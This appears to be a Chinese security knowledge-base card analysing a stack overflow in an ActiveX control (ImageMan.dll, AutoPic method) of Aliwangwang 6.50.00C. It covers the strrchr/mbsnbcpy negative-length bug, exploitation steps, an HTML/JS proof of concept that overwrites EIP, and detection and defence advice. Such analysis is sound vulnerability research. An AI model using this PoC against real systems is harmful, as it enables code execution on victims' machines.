---
id: binary-pwn-stack-win32-activex-mbsnbcpy-pointer-diff-underflow
title: Win32 ActiveX 栈溢出：WideCharToMultiByte 后 strrchr 未命中反斜杠，指针差负长度传给 mbsnbcpy 覆盖返回地址
type: scenario
domain: binary
path: binary/pwn/stack
technique: win32-activex-mbsnbcpy-pointer-diff-negative-length
aliases:
- AutoPic 栈溢出
- ImageMan.dll 溢出
- mbsnbcpy 负长度
- strrchr NULL 指针差下溢
- 阿里旺旺控件漏洞
- 旺旺 AutoPic
tags:
- pwn
- stack-overflow
- windows
- activex
- mbsnbcpy
- pointer-arithmetic
- integer-underflow
- com
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: 阿里旺旺 6.50.00C（ImageMan.dll，原文测试环境）
verification:
  verified_by: verifier-V788
  verified_at: '2026-11-14T22:29:10+08:00'
  notes: 已对照原文与图04-09核对：图04 AutoPic 入口 push [ebp+C]→WideCharToMultiByte；图05/06 转换后栈区 41414141 填充、call imageman.sub_1001C310→_mbsnbcpy；图07 EIP=41414141 ACCESS_VIOLATION；图08 IDA sub_1001C310 为 _mbsnbcpy 包装；图09 伪代码第23/28/33行 WideCharToMultiByte/strrchr(&MultiByteStr,92)/mbsnbcpy(...,v10-&MultiByteStr+1)，与卡内『无反斜杠→strrchr 返回 NULL→指针差负值→无符号巨大长度→栈溢出』分析一致。受影响版本按原文『准备环境：阿里旺旺6.50.00C』标注为『阿里旺旺 6.50.00C（ImageMan.dll，原文测试环境）』，已核对与原文一致。未验证点：exp 堆喷射细节原文未展开（图10 仅见弹出计算器），PoC 未本机复跑；原文匿名『某旺』但正文与截图（Pictool/ImageMan.dll、图01 桌面阿里旺旺\Pictool 目录）明确为阿里旺旺；frontmatter 无 sources/source_url。dup-scan 无涉及本卡 pair。
---

## 一句话结论

阿里旺旺 6.50.00C 的 `ImageMan.dll` 中 AutoPic 方法先用 `WideCharToMultiByte` 把调用者传入的宽字符串转成多字节存入栈缓冲区，再用 `strrchr(buf, '\\')` 求路径分隔符；当输入不含反斜杠时 `strrchr` 返回 NULL，随后 `mbsnbcpy(dst, src, v10 - &buf + 1)` 的指针差为负值、被当作巨大 `size_t` 长度，把攻击者缓冲区超长复制到栈上，覆盖返回地址（复现时 EIP=0x41414141），配合堆喷射可执行任意代码（原文 exp 弹出计算器）。

## 原理

- AutoPic 伪代码关键三行：
  - `WideCharToMultiByte(0, 0, lpWideCharStr, -1, &MultiByteStr, 260, 0, 0)`：宽字符转多字节，写入栈上 260 字节缓冲区；
  - `v10 = strrchr(&MultiByteStr, 92)`：92 是 `\`，意图取最后一个路径分隔符位置，用于截取目录部分；
  - `mbsnbcpy((unsigned __int8 *)&v15, (unsigned __int8 *)&MultiByteStr, v10 - &MultiByteStr + 1)`：把目录部分复制到另一个栈缓冲区。
- 传入纯 `A` 不含 `\` 时，`strrchr` 返回 `NULL`（0）；`v10 - &MultiByteStr + 1` 是两个指针相减再加 1，结果为负值。`mbsnbcpy` 第三个参数是无符号 `size_t`，负值被解释为接近 2^32 的巨大长度，拷贝不再受目标缓冲区大小限制，沿源串一直复制到 NUL，覆写相邻栈数据与保存的返回地址。
- 崩溃时栈上被 0x41 填满、EIP=0x41414141，说明返回地址已被输入完全控制；原文 exp 使用堆喷射（未展开细节）布置 shellcode 后执行任意代码（结果弹计算器）。
- 同类模式：凡「用指针差/查找结果直接当长度」且未对查找失败（NULL）或负差值做检查的代码，都可能把负长度变成巨大的无符号长度，形成栈/堆溢出。

## 触发条件

- 安装存在漏洞的阿里旺旺 6.50.00C（`ImageMan.dll` 注册为 ActiveX 控件），IE 可加载该控件。
- 页面脚本能调用 `AutoPic` 并传入超长且不含反斜杠 `\` 的字符串（宽字符串参数）。
- 目标为 32 位 Windows（原文 XP），无 DEP/ASLR 缓解或可被堆喷射绕过（原文 exp 采用堆喷射）。

## 利用步骤

1. 注册/确认控件：`ImageMan.dll` 已注册，页面通过 CLSID `128D0E38-1FF4-47C3-B0F7-0BAF90F568BF` 实例化。
2. 构造 PoC：JS 生成 2068 个 `A` 的字符串并调用 `target.AutoPic(buffer, "defaultU")`。
3. 调试确认：在 `OLEAUT32!DispCallFunc` 下断进入 AutoPic，观察 `WideCharToMultiByte` 后栈缓冲区被 41 填充、`strrchr` 返回 0、`mbsnbcpy` 长度参数为负。
4. 放行后 EIP=0x41414141，确认返回地址可被控制。
5. 利用：按偏移把返回地址替换为堆喷射/跳板地址，布置 shellcode（原文 exp 采用堆喷射，细节未公开），执行任意代码。

## PoC

```html
<html>
<body>
<object classid="clsid:128D0E38-1FF4-47C3-B0F7-0BAF90F568BF" id="target"></object>
<script>
var buffer = '';
while (buffer.length < 2068) buffer += "A";
alert("bp*");
target.AutoPic(buffer, "defaultU");
</script>
</body>
</html>
```

```text
# 预期：IE 崩溃，EIP=41414141（ACCESS_VIOLATION），栈区被 41414141 填充
# 原文 exp（含堆喷射）运行后弹出计算器
```

## 变体与关联

- 变体：若输入包含 `\`，`v10` 非空且长度被限制在目录部分，不触发；攻击要点是「超长 + 无反斜杠」。
- 变体：同类指针差/查找失败未检查的长度下溢模式见 [[binary-pwn-stack-abs-intmin-negative-remainder-stack-overflow]]、[[binary-pwn-heap-custom-allocator-negative-size-alignment-overflow]] 等负数长度类卡片。
- 关联：[[code-analysis-dynamic-debugging-activex-oleaut32-dispcallfunc]]（本案例的控件方法调试定位方法）。
- 边界：现代系统/浏览器不再加载该 ActiveX；DEP/ASLR 开启且无绕过时仅崩溃；原文 exp 的堆喷射细节未给出，复现需自行构造。

## 检测与防御

- 防御（开发者）：对字符串查找结果做 NULL 检查，长度必须校验 `>0 && <= sizeof(dst)`；用 `strncpy_s`/`memcpy_s` 等安全函数替代 `mbsnbcpy`，并在转换/截断时确保 NUL 终止。
- 防御（用户/企业）：禁用或移除不必要的 ActiveX 控件（kill-bit）、升级软件、使用现代浏览器；对必须使用的老控件做网络隔离。
- 检测：崩溃报告中 EIP 为可控模式（如 0x41414141）、IE 进程加载老控件 DLL 后异常；审计二进制中 `strrchr`/`strchr` 返回值直接参与长度计算、再传给 `mbsnbcpy`/`strcpy` 的代码模式。
